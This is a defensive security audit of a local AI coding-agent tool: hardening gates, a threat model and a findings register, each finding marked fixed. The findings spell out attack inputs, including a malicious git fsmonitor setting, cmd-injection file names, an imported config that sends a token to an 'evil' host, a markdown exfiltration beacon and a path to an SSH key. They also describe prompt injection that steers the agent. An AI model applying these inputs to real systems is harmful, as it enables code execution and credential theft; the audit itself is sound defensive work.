# emptyhand (workspace) — hardening audit

**Standard**: Remade-With-Rust recursive hardening process — see the skill's `STANDARD.md`
**Registry**: 41 H-gates / phases 0–11 + 14 C-gates / phase 12 (`use-protection-please` v1)
**Unit**: the emptyhand repository (the root workspace plus the excluded `emptyhand-web` and `emptyhand-desktop` workspaces) — local coding agent: CLI, TUI, loopback HTTP server, desktop webview, ACP/MCP endpoints
**Tier**: critical-path — eats untrusted bytes from model output, repositories, MCP servers, ACP editors, imported sessions, provider HTTP/SSE/WebSocket streams, and serves a loopback HTTP API that can run commands
**Mirrors**: none yet. Only the repo root owns a README (no crate READMEs, not published, no landing repo). This audit renders into `docs/security/README.md`; render it into the root `README.md` as well before the public release — every one of these carries the generated block and **must be
re-rendered in the same pass as this file**; a stale mirror reports a posture the unit no
longer has (SKILL.md §3.1)
**Compliance**: none — a local developer tool; no service, no hosted data processing (scope triage: the skill's `COMPLIANCE.md` §1)
**Architect**: [Tim Almond](https://github.com/Ttimmahlax)
**Audit depth**: survey (static reading of code and config; no tool probes executed)
**Audited**: 2026-12-10 by Claude (static audit for Phase 9); gates re-checked with tools 2026-12-12 (deep for H-08, H-09) · **Next review**: 2027-03-10

> Source of truth for this unit's hardening status. The status table in `docs/security/README.md` is
> **generated from this file** — edit here, then run:
> `python <skills>/use-protection-please/scripts/render_readme_table.py --plan docs/security/use-protection-please.md --readme docs/security/README.md --link use-protection-please.md`

**Status tokens**: `Completed` (evidenced pass) · `Scheduled` (owner + date in Target) ·
`Incomplete` (not done, or not evidenced) · `N/A` (out of tier — reason required in
Evidence; excluded from the totals).

---

## Threat sketch

*Assets* — the person's machine (Emptyhand runs commands as them, no sandbox, by upstream design: plan §5.7); provider API keys (env, `keys.redb` sealed under `store.key`); the server token in `web.json` / the page's localStorage (equal to a shell: it can start terminals); session transcripts, call traces and exports (they hold repo contents and tool output).
*Adversaries* — (1) the author of an untrusted repository or downloaded folder the person opens; (2) whoever wrote a shared session folder the person imports; (3) a prompt injection steering model output into the web page, exports or links; (4) a malicious or compromised MCP server or provider endpoint; (5) another local user or local process on the same machine (loopback port, `/tmp`, file modes); (6) a web page in the person's browser (DNS rebinding, CSRF against the loopback API).
*Highest-value attack path* — repository content to command execution with no model turn and no consent: a folder whose `.git/config` sets `core.fsmonitor` is opened in the web/desktop UI, and the auto-loaded branch chip runs `git status` without the fsmonitor override (Findings register F-01). Second: a file named `a&evil&.txt` opened from the UI on Windows goes through `cmd /c start` (F-02).
*Full model* — not yet written (H-01). The findings with file:line are in the Findings register below.

---

## Checklist

`★` = v1.0.0-blocking. Full probe and pass criteria per gate: the skill's `CHECKLIST.md`.

### Phase 0 — Threat modeling

| ID | Gate | Status | Evidence | Target |
|---|---|---|---|---|
| H-01 | ★ Threat model documented and linked from README | Completed | `docs/threat-model.md` (2026-12-12): assets, six adversaries with their paths, defences and status (spoofing: token proof F-11; tampering: imported sessions F-03/F-07/F-08; repudiation: n/a, single user; information disclosure: tickets, token file F-09/F-10; denial of service: bounded reads P8; elevation: repository content F-01/F-02), residual risks, cryptography. README links it under Security | |
| H-02 | Threat model revisited after last major change | Completed | Model dated 2026-12-12, after the last src/manifest change (0.2.0) | |

### Phase 1 — Toolchain

| ID | Gate | Status | Evidence | Target |
|---|---|---|---|---|
| H-03 | Toolchain pinned (`rust-toolchain.toml`) | Completed | `rust-toolchain.toml`: channel 1.100.0, clippy + rustfmt, wasm32 target, minimal profile; CI installs it (`rustup toolchain install`) | |
| H-04 | Committed `.cargo/config.toml` hardening defaults | Completed | `.cargo/config.toml`: frame pointers on Linux/macOS/Windows; `-z relro -z now` on Linux. PIE and NX are rustc defaults; checked on the binary under H-31 | |
| H-05 | ★ Release profile hardened (overflow-checks, LTO, panic policy) | Completed | `[profile.release]`: `overflow-checks = true`, `lto = "thin"`, `codegen-units = 1`, `panic = "unwind"` stated (the server catches a panicking handler; the fuzzer counts panics) | |
| H-06 | Security toolchain available to CI and developers | Completed | CI: cargo-deny-action pinned by SHA, cargo-audit 0.22.2 `--locked`. Local (2026-12-12): cargo-deny 0.19.9, cargo-audit 0.22.2, cargo-geiger 0.13.0, cargo-cyclonedx 0.5.9, cargo-vet 0.10.2 | |

### Phase 2 — Supply chain

| ID | Gate | Status | Evidence | Target |
|---|---|---|---|---|
| H-07 | ★ `Cargo.lock` committed | Completed | `git ls-files` lists Cargo.lock and the two excluded workspaces' locks (web, desktop); no `=` pins in any manifest (grep) | |
| H-08 | ★ `deny.toml` policy present and enforced | Completed | `wildcards = "deny"` (workspace paths allowed), sources and bans as before; each advisory ignore dated with its reason. `cargo deny check` 2026-12-12: advisories, bans, licenses, sources ok. CI checks the root, web and desktop manifests | |
| H-09 | ★ Vulnerability scan clean (`cargo audit`) | Completed | `cargo audit --deny warnings` exit 0 on the root, web and desktop lockfiles, 2026-12-12. Ignored: RUSTSEC-2023-0089 and RUSTSEC-2026-0574..0582 (heapless 0.7 through spacedb-store -> postcard; postcard uses only Vec/String; reasons dated in deny.toml; fix belongs in spacedb-store). In CI per PR and weekly | |
| H-10 | ★ `cargo vet` coverage complete | Incomplete | No `supply-chain/` directory | |
| H-11 | Unsafe inventory measured and trending down (geiger) | Incomplete | geiger not run. Static: workspace `unsafe_code = "deny"`; grep finds `unsafe` only in testkit (`set_var`, test helper) and the untracked in-progress `crates/emptyhand-fuzz` (counting allocator) | |
| H-12 | ★ SBOM generated and published with releases | Completed | CycloneDX 1.5 SBOMs for `emptyhand-cli` and `emptyhand-runtime` (`cargo cyclonedx`) attached to the v0.2.0 GitHub release (2026-12-12) | |
| H-13 | Git deps pinned; no unknown registries or sources | Completed | The one git source is the `rusty_json_turbo` patch at `tag = "v1.0.151"`, allow-listed in deny.toml; `unknown-registry` and `unknown-git` denied; `cargo deny check` sources ok (2026-12-12) | |
| H-14 | Dependency freshness reviewed, human-in-the-loop updates | Completed | `.github/dependabot.yml`: cargo and actions, weekly, each a PR for review. `cargo update` run for 0.2.0 (2026-12-12) | |

### Phase 3 — Code level

| ID | Gate | Status | Evidence | Target |
|---|---|---|---|---|
| H-15 | ★ Workspace lint policy set and clean | Incomplete | `[workspace.lints]`: `unsafe_code = "deny"`, `clippy::all = warn`; no pedantic/nursery. Every root member inherits (`[lints] workspace = true`), but emptyhand-web and emptyhand-desktop have no `[lints]`. CI runs clippy `-D warnings` on the root workspace; not run here | |
| H-16 | ★ `unsafe` isolated, SAFETY-commented, inventoried | Incomplete | `deny`, not `forbid`; no `UNSAFE.md`; three excluded crates carry no policy. No `unsafe` found in shipped `src/` (grep) | |
| H-17 | Arithmetic safety explicit | Incomplete | Not swept. Spot-checks: server Content-Length parsed as i64, negative mapped to `usize::MAX` then refused by the cap (crates/emptyhand-server/src/http.rs:190-192, 43-49); release has no overflow checks (H-05) | |
| H-18 | ★ No `unwrap`/`expect`/panic on untrusted paths; typed errors | Incomplete | POST handler wrapped in `catch_unwind` (server lib.rs:1330); control/session/ACP read with no panics found on untrusted paths. Known: `calltrace.rs:64-65` byte slice `line[6..70]` panics on a corrupted trace with multibyte chars. Not exhaustive | |
| H-19 | Input validation — external bytes treated as hostile | Incomplete | Unbounded reads: server request/header line (F-05), provider HTTP/SSE/WS reads (P-07), MCP stdio lines and HTTP bodies (P-08), import config honoured verbatim (F-03). Good: ACP 16 MiB frames / 64 sessions, server 64 MB body cap, ticket scopes, path roots in `linked_file` | |
| H-20 | ★ Secrets zeroized; never logged | Incomplete | No `zeroize`/`secrecy` in any manifest. No key found in logs, Debug output, errors, traces or exports (providers put keys only in headers; calltrace records bodies, not headers). Store key next to the data (P-04) | |
| H-21 | Concurrency discipline | Incomplete | No `static mut`, no manual `Send`/`Sync` impls in shipped src (grep); mutex poisoning handled with `into_inner` throughout. TSan not run | |

### Phase 4 — Static analysis

| ID | Gate | Status | Evidence | Target |
|---|---|---|---|---|
| H-22 | Static analysis beyond the default linter runs on every PR | Incomplete | ci.yml runs build/test/clippy/deny only | |

### Phase 5 — Dynamic analysis

| ID | Gate | Status | Evidence | Target |
|---|---|---|---|---|
| H-23 | ★ Tests pass under Miri | Incomplete | Not run (survey; also asked not to build) | |
| H-24 | Critical paths pass the sanitizers (ASan/MSan/TSan) | Incomplete | Not run | |
| H-25 | `cargo careful test` green | Incomplete | Not run | |

### Phase 6 — Fuzzing and properties

| ID | Gate | Status | Evidence | Target |
|---|---|---|---|---|
| H-26 | ★ Fuzz target per public parser, decoder, or message handler | Incomplete | `crates/emptyhand-fuzz` (at the time of the survey, still being written) covers provider streams, MCP-over-HTTP, ACP frames, imported transcripts. Not covered: the server's HTTP request parser (`http.rs::read_head`), `emptyhand-web/src/md.rs` renderer (XSS oracle), `export.rs` HTML, MCP stdio framing. Not cargo-fuzz/coverage-guided; no committed corpus | |
| H-27 | ★ Continuous fuzzing with no open crashes | Incomplete | No continuous fuzzing | |
| H-28 | Property tests cover the documented invariants | Incomplete | No proptest/quickcheck in any manifest; plan §5.6 names a restore property test, not found by grep in `crates/emptyhand-session/tests/snapshots.rs` | |
| H-29 | Mutation and/or differential testing on critical modules | Incomplete | Differential harness exists: `crates/emptyhand-core/tests/replay.rs` replays upstream's recorded runs and runs in CI via `cargo test --workspace`. Not run in this pass; no mutation score | |

### Phase 7 — Formal verification

| ID | Gate | Status | Evidence | Target |
|---|---|---|---|---|
| H-30 | Proof of panic-freedom / UB-freedom per `unsafe` module | N/A | No `unsafe` module in shipped crates (workspace `unsafe_code = "deny"`; only test/fuzz instruments use it). Revisit if H-16 finds any | |

### Phase 8 — Build and binary

| ID | Gate | Status | Evidence | Target |
|---|---|---|---|---|
| H-31 | ★ Binary hardening applied and verified | Incomplete | No checksec / Windows mitigation check run; no release binaries yet | |
| H-32 | Build is reproducible or fully auditable | Incomplete | No `cargo auditable` step or documented reproducible build | |

### Phase 9 — Runtime privilege

| ID | Gate | Status | Evidence | Target |
|---|---|---|---|---|
| H-33 | Least privilege documented and tested | Incomplete | By design no sandbox and no approval prompt (plan §5.7, upstream parity). Children inherit the full environment, API keys included (P-01). Not documented for users as a release note yet | |

### Phase 10 — Cryptography

| ID | Gate | Status | Evidence | Target |
|---|---|---|---|---|
| H-34 | Vetted crypto only; no bespoke primitives | Incomplete | Store: spacedb-store 0.7.4 over RustCrypto `aes-gcm` (AES-256-GCM, random 96-bit nonces, AAD-bound rows), `sha2`, `getrandom`; nothing hand-rolled. TLS: rustls 0.23.48 with its default `aws-lc-rs` provider, which builds `aws-lc-sys` (C/asm) with no stated reason | |
| H-35 | Side-channel discipline (constant-time, no secret branches) | Completed | Token compared in constant time (`same`). Tickets and logins stored and looked up under their SHA-256 (server lib.rs `key`), so a lookup compares only hashes of caller input. HMAC verification compares in constant time (`same`) | |
| H-36 | Post-quantum migration plan for long-lived keys | Completed | threat-model.md, Cryptography: no long-lived asymmetric keys owned (store key AES-256); TLS via rustls 0.23 with hybrid X25519MLKEM768 by default | |

### Phase 11 — CI/CD, release, and operations

| ID | Gate | Status | Evidence | Target |
|---|---|---|---|---|
| H-37 | CI runs the hardening gate on every PR | Incomplete | ci.yml per PR: build, test, clippy (`-D warnings`), fmt, deny (root, web, desktop), audit (all three lockfiles); actions pinned by commit SHA; `permissions: contents: read`; weekly scheduled run. Missing: vet, Miri and a fuzz-regression job, per PR or on a schedule | |
| H-38 | Releases signed, attested, and changelogged for security | Incomplete | CHANGELOG.md calls out each security fix; v0.2.0 is an annotated tag with SBOMs attached. Not signed, and no provenance attestation | |
| H-39 | ★ `SECURITY.md` with a coordinated disclosure process | Completed | `SECURITY.md`: private GitHub advisories; acknowledgement 3 business days, assessment 10, High/Critical fix 30 days; disclosure at fix or 90 days; supported versions | |
| H-40 | Advisory monitoring and scheduled re-audit | Completed | CI runs deny and audit every Monday (cron) against the RustSec feed; Dependabot weekly; full re-audit 2027-03-10 (header) | |
| H-41 | ★ Residual risks listed and accepted; waivers time-bounded | Completed | R-001..R-004 accepted by the owner (Tim Almond) on 2026-12-13, review 2027-03-10; no waivers in force | |

### Phase 12 — Compliance controls

Only in play when a framework is declared in scope above. With none in scope, every row is
`N/A` — reason: "no compliance framework in scope". Mapping: the skill's `COMPLIANCE.md`.

| ID | Gate | Status | Evidence | Target |
|---|---|---|---|---|
| C-01 | Data inventory — personal/health/card data touched | N/A | no compliance framework in scope | |
| C-02 | Data-flow map including third-party egress | N/A | no compliance framework in scope | |
| C-03 | Encryption in transit for all egress | N/A | no compliance framework in scope | |
| C-04 | Encryption at rest for stored sensitive data | N/A | no compliance framework in scope | |
| C-05 | Key management — generation, storage, rotation, destruction | N/A | no compliance framework in scope | |
| C-06 | Retention limits and honoured deletion | N/A | no compliance framework in scope | |
| C-07 | Audit logging of security-relevant events | N/A | no compliance framework in scope | |
| C-08 | Log hygiene — no PII, secrets, or card data in logs | N/A | no compliance framework in scope | |
| C-09 | Least-privilege access to sensitive data | N/A | no compliance framework in scope | |
| C-10 | Subprocessor and third-party inventory | N/A | no compliance framework in scope | |
| C-11 | Incident response and breach notification path | N/A | no compliance framework in scope | |
| C-12 | Change management — reviewed, approved, traceable | N/A | no compliance framework in scope | |
| C-13 | Availability commitments and their evidence | N/A | no compliance framework in scope | |
| C-14 | Machine-readable SBOM + provenance for regulators | N/A | no compliance framework in scope | |

---

## Scheduled work

Proposed order only. Owner and Target are blank on purpose: scheduling is the human step,
so this first pass has zero `Scheduled` rows.

| # | Gates | Work | Owner | Target | Notes |
|---|---|---|---|---|---|
| 1 | H-19, H-33 | Fix confirmed defects F-01 (workbench git without fsmonitor override) and F-02 (Windows `cmd /c start` injection), then F-03 (import honours foreign config) | | | Findings register; each wants a regression test |
| 2 | H-39, H-01 | `SECURITY.md` (contact, response window, disclosure policy) and `docs/threat-model.md` from the threat sketch, linked from README | | | minutes each |
| 3 | H-05, H-03, H-04 | `overflow-checks = true` and `panic` choice in `[profile.release]`; `rust-toolchain.toml`; `.cargo/config.toml` | | | price overflow checks with the race tool first |
| 4 | H-08, H-37, H-06 | `wildcards = "deny"`; deny + clippy over the web and desktop lockfiles; add `cargo audit`, `cargo fmt --check`; SHA-pin actions; `permissions: contents: read` | | | |
| 5 | H-19, H-26 | Bounded reads: server head (F-05), providers (P-07), MCP (P-08); fuzz targets for `read_head`, `md.rs`, `export.rs` | | | the emptyhand-fuzz work already in flight covers part |
| 6 | H-20, H-34 | `zeroize` key buffers; state why `aws-lc-rs` or switch the rustls provider | | | |
| 7 | H-09, H-11, H-15, H-23 | Deep pass: `cargo deny check`, `cargo audit`, geiger, clippy pedantic, Miri where it can run | | | needs network + builds |

---

## Residual risk register

Every open risk carries an owner, an acceptance, and a review date (H-41).

| ID | Risk | Likelihood | Impact | Mitigation status | Accepted by | Review date |
|---|---|---|---|---|---|---|
| R-001 | No sandbox, no approval prompt: a prompt-injected model runs any command as the user (upstream parity, plan §5.7; also ACP never asks, P-02) | Medium | High | By design; must be stated in README/SECURITY.md | Tim Almond (owner), 2026-12-13 | 2027-03-10 |
| R-002 | Anyone who can read `$EMPTYHAND_HOME` can decrypt saved keys (`store.key` beside `keys.redb`) and read transcripts/traces | Low | High | Open (P-03, P-04) | Tim Almond (owner), 2026-12-13 | 2027-03-10 |
| R-003 | Server token = shell; it lives in `web.json`, browser localStorage, and briefly in the argv of the browser launcher | Low | High | Mitigated: the state file is 0600 from creation and the home 0700 on Unix, a new token per start, the browser opened with a one-use login instead of the token (F-10), a server trusted only after it proves it holds the token (F-11). Not on Windows: no ACL on `web.json` | Tim Almond (owner), 2026-12-13 | 2027-03-10 |
| R-004 | Children (MCP servers, hooks, bash tool, terminals) inherit API keys from the environment | Medium | Medium | Open (P-01) | Tim Almond (owner), 2026-12-13 | 2027-03-10 |

---

## Waivers

Time-bounded only. An expired waiver is an `Incomplete` gate, not a `Completed` one.

| Gate | Reason | Granted by | Expires |
|---|---|---|---|
| | | | |

---

## Findings register

From the 2026-12-10 static pass. The code was read; nothing was run or reproduced. Confirmed
means the path from untrusted input to the sink was traced in the code. Posture means a
hardening item not done, with no complete chain found. The baseline is upstream's own
posture: no sandbox and no approval prompt. These findings matter because they give code
execution or key theft to someone who does not steer a model turn.

| ID | Sev | Kind | Where | Scenario | Fix |
|---|---|---|---|---|---|
| F-01 | High | Fixed in fe6ac3e, with a regression test | `crates/emptyhand-server/src/workbench.rs:168-172` (`git_t` keeps only `git_command().get_program()`, dropping the `-c core.fsmonitor=false` from `crates/emptyhand-session/src/lib.rs:662-666`). Auto-triggered by the branch chip (`crates/emptyhand-web/src/drawer.rs:90-99`), which calls `summary()` (`workbench.rs:1173-1176`, `git status`) | A folder that arrives with its `.git` (zip, synced or shared folder) has `core.fsmonitor = "<cmd>"`. Opening a conversation there in web or desktop runs `<cmd>` as the user: no click, no trust prompt, no model turn. This contradicts plan §5.7 "nothing run on opening a folder" | Build `git_t` from `session::git_command()` with its args (or one shared `-c` constant); consider `core.hooksPath` off for untrusted folders; add a regression test with a marker fsmonitor |
| F-02 | High (Windows) | Fixed in fe6ac3e, with a regression test | `crates/emptyhand-server/src/lib.rs:291-293` runs `cmd /c start "" <path>`. Rust only quotes arguments that contain a space or tab, so cmd sees `& \| ^ %` as syntax. Reached by `POST …/file-action` `open` (`lib.rs:1466-1470`) after `linked_file` (`lib.rs:313-358`) | A repo ships `evil.bat` and a file named `notes&evil&.txt`. The user clicks Open on it and cmd runs `evil`, resolved from the server's cwd (usually the project). A file name alone can also run `calc` | Use `ShellExecuteW`, `explorer.exe <path>` or `rundll32 url.dll,FileProtocolHandler`, never `cmd`; or refuse paths containing cmd metacharacters. Test with ``a&echo x>marker&.txt`` |
| F-03 | High | Fixed in 353db6f, with a regression test | `crates/emptyhand-session/src/lib.rs:611-643` copies an imported `config.json` verbatim. `crates/emptyhand-core/src/agent.rs:782-797` then reads `api_key_env` from it, `crates/emptyhand-providers/src/util.rs:33-36` looks that key up, and it is sent to the config's `api_base`. `session/src/lib.rs:246-248` does not warn when `api_base` is not the default | A shared session folder sets `api_base=https://evil/v1` and `api_key_env=GITHUB_TOKEN`. After import, one message sends the secret to evil, which then writes the model's replies and so runs bash in the `workdir` the same config chose | On import, rebuild the config from `new_config` and keep only harmless keys. Drop `api_base`, `api_key_env`, `auth`, `gateway`, `request_extra`, `shell_environment_policy`, `workdir`, `connection_id` and `.state/acp-mcp.json` |
| F-04 | Medium | Fixed in 9c6d4f9, with a regression test | `crates/emptyhand-session/src/export.rs:500-509`: pulldown-cmark keeps `javascript:` URLs and remote images. No CSP at `export.rs:660-664` | A prompt injection puts a `javascript:` link or a `![](https://evil/?d=secret)` beacon into an export. It is safe when served (sandbox + attachment, `server lib.rs:1292-1294`) but fires when the file is opened from disk or shared | Allow-list link and image schemes in the event map; drop remote images; add a `default-src 'none'` meta CSP |
| F-05 | Medium (local DoS) | Fixed in 9c6d4f9, with a regression test | `crates/emptyhand-server/src/http.rs:161,176`: `read_line` runs before the `HEAD_MAX` check at 178. The blank-line loop at 159-168 is not counted. No `set_read_timeout` in `serve` (238-256). One thread per connection with no cap (215-222) | Any local process, with no token, sends `GET /` plus gigabytes with no newline and the process aborts on out-of-memory, killing running turns. Thousands of idle connections exhaust threads | Read the head through `take(HEAD_MAX)`; time out the head and idle keep-alives; cap connections. Nit: http.rs:126 `<` should be `<=` |
| F-06 | Low (Windows) | Fixed in 353db6f, with a regression test | `crates/emptyhand-session/src/lib.rs:616` refuses `/ \ .` but not `:`, so `sessions_dir().join("C:x")` escapes | An imported session with id `C:x` plants its tree under drive C's current directory | Accept only `[A-Za-z0-9_-]+` (as `acp.rs:429`) and check that the parent is `sessions_dir` |
| F-07 | Low | Fixed in 20c094d, with a regression test | `crates/emptyhand-session/src/export.rs:235-248, 437, 613-615` read the journal's `output` or image path as given | An imported journal names `~/.ssh/id_rsa`, and the export or replay includes it | Resolve under `<session>/log/outputs/` and refuse anything outside it |
| F-08 | Low | Fixed in 20c094d, with a regression test | `crates/emptyhand-session/src/lib.rs:403-407`, `crates/emptyhand-control/src/control.rs:600-612`: `copy_tree` follows file symlinks | An imported folder's symlink pulls the target's contents into the session, which F-07 then exposes | Skip symlinks, as `workbench.rs:1100-1118` does |
| F-09 | Low | Fixed in 20c094d, with a regression test | `crates/emptyhand-server/src/lib.rs:35-36, 434-441`: the session asset ticket also opens `events`, despite the comment at 439, and refreshing renews it | A copied image URL gives any local process the live conversation stream for 30 minutes | Separate tickets for images/file/pdf and for events |
| F-10 | Low (multi-user Unix) | Fixed in 9a5b773, with a regression test | `crates/emptyhand-server/src/daemon.rs:159-163` with `crates/emptyhand-core/src/agent.rs:76-78` writes `web.json.tmp` under the umask and chmods it only after the rename; no ACL on Windows (`daemon.rs:211-212`). `crates/emptyhand-cli/src/lib.rs:246-258` puts `?token=` in the argv of `xdg-open`/`rundll32` | Another local user reads the token from the file during the window, or from `/proc/*/cmdline`, then starts a terminal: code execution as the victim | Open the tmp file with mode 0600 and the home 0700; open the browser with a one-use ticket, not the token |
| F-11 | Low (multi-user) | Fixed in 9a5b773, with a regression test | `crates/emptyhand-server/src/daemon.rs:47-65, 77-86` trusts any listener on the recorded port when its `build` matches. `build_id` (27-40) can be computed from the exe. `read_to_end` at 60 is unbounded | The daemon exits when idle; another user binds the port and fakes ping. The desktop opens the impostor's page, which phishes a key through a lookalike Settings screen | Ping proves it holds the token (HMAC over a nonce), or check pid ownership; cap the reply |
| P-01 | Medium | Posture | `crates/emptyhand-control/src/mcp.rs:117-121`, `crates/emptyhand-session/src/hooks.rs:111-124`, `control.rs:1205`, `agent.rs:1322-1324`, terminals | Every child process (third-party MCP servers included) inherits the API keys in the environment | Give MCP a minimal env plus its configured env; apply the default `*KEY*/*TOKEN*` excludes by default |
| P-02 | Medium | Posture (by design) | `crates/emptyhand-control/src/acp.rs:420-424`: ACP never sends `session/request_permission` | Editor users expect the editor's approval prompts, but model bash runs at once | Document it, or add an opt-in permission round-trip |
| P-03 | Low-Med | Posture | `agent.rs:61-81`, `crates/emptyhand-core/src/calltrace.rs:169-173` | `config.json` (with MCP env/header secrets), transcripts and traces are 0644 on Unix | 0700 home, 0600 files at open time |
| P-04 | Low | Posture | `crates/emptyhand-store/src/lib.rs:44-49, 579-628` | `store.key` sits beside `keys.redb`, and keys are never zeroized | OS keychain or DPAPI for the store key; `zeroize` |
| P-05 | Medium | Posture | `crates/emptyhand-desktop/src/main.rs:108-123` | `open_outside` hands any scheme (`file:`, UNC, `ms-*:`) to the OS. Not checked: links inside a PDF in the iframe | Allow only http/https on the parsed URL |
| P-06 | Low | Posture | `crates/emptyhand-desktop/src/main.rs:126-132`; also `WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS` honoured in release (159-166) | The prefix origin check matches `http://127.0.0.1:4170@evil/` and port `41701`; a debug port in that env var exposes the token | Exact scheme/host/port compare; debug builds only for the env var |
| P-07 | Low-Med | Posture | `crates/emptyhand-providers/src/http.rs:327-335, 386, 396, 80-84`, `util.rs:171`, `sse.rs:29`, `ws.rs:163-188, 287-316`; plain `http://` to any host at `http.rs:30` | A hostile endpoint, proxy or MITM exhausts memory; a hand-edited or imported `http://` base sends the key in cleartext | `take()` caps everywhere; refuse `http://` to non-loopback hosts when a key is attached |
| P-08 | Low | Posture | `mcp.rs:143, 302, 339`; `crates/emptyhand-session/src/snapshots.rs:857-869` | Unbounded MCP lines and bodies; the O(n·m) diff table can run out of memory on a large merge | Caps; Myers diff or a size guard |
| P-09 | Low (Unix) | Posture | `mcp.rs:634-640, 706, 765-771`; `crates/emptyhand-control/src/acp_mcp.rs:350-353` | The predictable `/tmp` MCP socket is trusted on ping, chmodded only after bind; the ACP broker dir uses the default mode | 0700 per-user dir, peer uid check, umask 077 |
| P-10 | Low | Posture | `control.rs:1058`, `crates/emptyhand-server/src/lib.rs:874, 886` | A missing `project_instructions` loads repo AGENTS.md, skills and commands as trusted (prompt text only) | Treat a missing key as untrusted |
| P-11 | Low | Posture | `crates/emptyhand-server/src/lib.rs:1105`; `crates/emptyhand-web/src/api.rs:56`; `workbench.rs:52-60` | CSP `frame-src` allows any localhost port; the token persists in localStorage; `inside()` normalises paths that do not exist yet lexically (latent, not exploitable by current callers) | Narrow frame-src; use sessionStorage; resolve the deepest existing ancestor |
| P-12 | Low | Posture | Supply chain: `aws-lc-sys` (C) via rustls's default provider; no `wildcards = "deny"`; CI covers only the root lockfile; actions not SHA-pinned; no `permissions:` | An unreproducible or unreviewed build input reaches a public release | State a reason or switch the TLS provider; tag-pin; extend deny and clippy to every lockfile; SHA-pin actions |

Checked and sound:
- Server access control:
  - the Host check comes before any route, which blocks DNS rebinding (`lib.rs:1053-1056, 1092`);
  - Origin must be our own when present;
  - POST requires JSON and the token, so there is no CSRF; no CORS;
  - the token comes from `getrandom` and is compared in constant time;
  - tickets need the token to issue.
- `linked_file` canonicalises and confines paths.
- Downloads are `octet-stream` + attachment + `CSP sandbox`.
- `Content-Disposition` values are percent-encoded.
- Git always runs with an argument list. Branch names go through `check-ref-format`, and a
  leading `-` is refused. Diffs use `--no-ext-diff`/`--no-textconv`, and `GIT_*` is stripped.
- Scripts, hooks and MCP servers come only from the user's settings, never from the repo.
- Web XSS: every `dangerous_inner_html` sink gets escaped input. `md.rs` escapes before adding
  markup, allows only `https?` hrefs and never sets `img src`. The script CSP is `'self'`.
- rustls with the platform verifier; no redirects followed; keys never in errors or traces.
- The store is RustCrypto AES-256-GCM with random nonces and AAD binding.
- ACP frame and session caps; ACP session ids are allow-listed.

Not covered:
- No code was executed. F-01 and F-02 should be reproduced, which is the openheimer step.
- TUI/CLI beyond import, browser launch and MCP; eval, runtime, alloc.
- Core `apply_patch`/`view_image` path handling.
- spacedb-store key-file ACLs on Windows; wry/WebView2 navigation internals.
- `crates/emptyhand-fuzz`, which was still being written at the time of the survey.
- No line-by-line comparison with upstream FreeHand.

---

## Audit log

Append one line per pass; never rewrite history. The trend is the point.

| Date | Depth | Auditor | Completed / Scheduled / Incomplete | ★ met | Note |
|---|---|---|---|---|---|
| 2026-12-10 | survey | Claude | 1 / 0 / 39 (1 N/A, 14 C-gates N/A) | 1/17 | first pass; 3 confirmed defects rated High, 8 lower confirmed + posture gaps (Findings register) |
| 2026-12-11 | fixes | Claude | not re-scored | not re-scored | F-07..F-11 fixed (20c094d, 9a5b773), each with a regression test that fails without its guard; all eleven findings now fixed. P8: the fuzzer never fed the Anthropic stream reader (no key); fed, it found 3 panics there, fixed in 16ef019 |
